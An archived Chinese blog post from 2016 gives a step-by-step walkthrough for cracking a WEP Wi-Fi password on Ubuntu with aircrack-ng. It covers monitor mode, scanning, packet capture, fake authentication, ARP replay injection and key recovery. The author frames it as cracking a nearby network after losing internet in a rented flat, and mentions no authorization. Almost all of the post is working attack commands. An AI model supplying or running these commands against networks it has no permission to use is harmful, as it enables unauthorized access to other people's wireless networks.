---
title: Ubuntu下破解WIFI密码
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/hacker/60.html
published_at: '2016-02-18'
archived_at: '2026-12-29'
category: 14-hardware-iot-ics
tags:
- hexo
- hexo-theme
- hexo-blog
- Ubuntu
- WIFI破解
- aircrack-ng
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:df70267f934f6bcc87eba93787993851f36d58ff3d895a9a7b181767f18bea6f
---

> **原文标题**：Ubuntu下破解WIFI密码
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/hacker/60.html>
> **发布日期**：2016-02-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在北京租得房子嘛,最近不知道为啥没网了，但是刚过完年 房东还没回北京呢，

于是打算学以致用,本机反正是Ubuntu,而且去年9月来北京的时候也带了无线网卡,那就破解一下吧！！

这里先把步骤和关键的地方记录一下,文章等我破解完了再发出来！！

(如果发现这篇文章不见了,不要紧,那就是我没破解成功,哈哈哈哈哈哈哈)

## 破解步骤

### 1.开启网卡monitor模式

```
ifconfig wlan1 down
iwconfig wlan1 mode monitor
ifconfig wlan1 up
```

### 2.扫描附近wifi

```
sudo airodump-ng mon0
```

### 3.抓包

```
sudo airodump-ng -c 6 --bssid AP'sMAC -w wep mon0
```

(-c 后面跟着的6是要破解的AP工作频道（channel），–bissid后面跟着的AP’sMac是要欲破解AP的MAC地址，-w后面跟着wep的是抓下来的数据包DATA保存的文件名，具体情况根据步骤2里面的在线AP更改频道和MAC地址，DATA保存的文件名可随便命名）

### 4.与AP建立虚拟连接

```
sudo aireplay-ng -1 0 -a AP's MAC -h MyMAC mon0
```

（-h后面跟着的MyMAC是自己的无线网卡的MAC地址，命令：

```
iwlist wlan0 scanning
```

可查看自己的MAC地址)

### 5.进行注入

成功建立虚拟连接后输入：

```
sudo aireplay-ng -2 -F -p 0841 -c ff:ff:ff:ff:ff:ff -b AP's MAC -h My MAC mon0
```

现在回头看下步骤3的终端是不是DATA在开始飞涨！

### 6.解密

收集有5000个以上的DATA之后，另开一个终端，输入：

```
sudo aircrack-ng wep*.cap
```

进行解密

（如果没算出来的话，继续等，aircrack-ng 会在DATA每增加多5000个之后就自动再运行，直到算出密码为至）

### 7.关闭monitor模式

```
sudo airmon-ng stop mon0
```

### 一些参考

[Ubuntu下破解WLAN无线网络密码资料](http://blog.sina.com.cn/s/blog_55e606c20100k25m.html)
[Aireplay-ng 的 6 种攻击模式详解](http://blog.sina.com.cn/s/blog_3c2bf90a01019yoj.html)
[利用aircrack-ng工具获取附近wifi的密码](http://www.sxt.cn/u/4647/blog/5665)
[WPA-PSK无线网络破解原理及过程](http://www.freebuf.com/articles/wireless/58342.html)
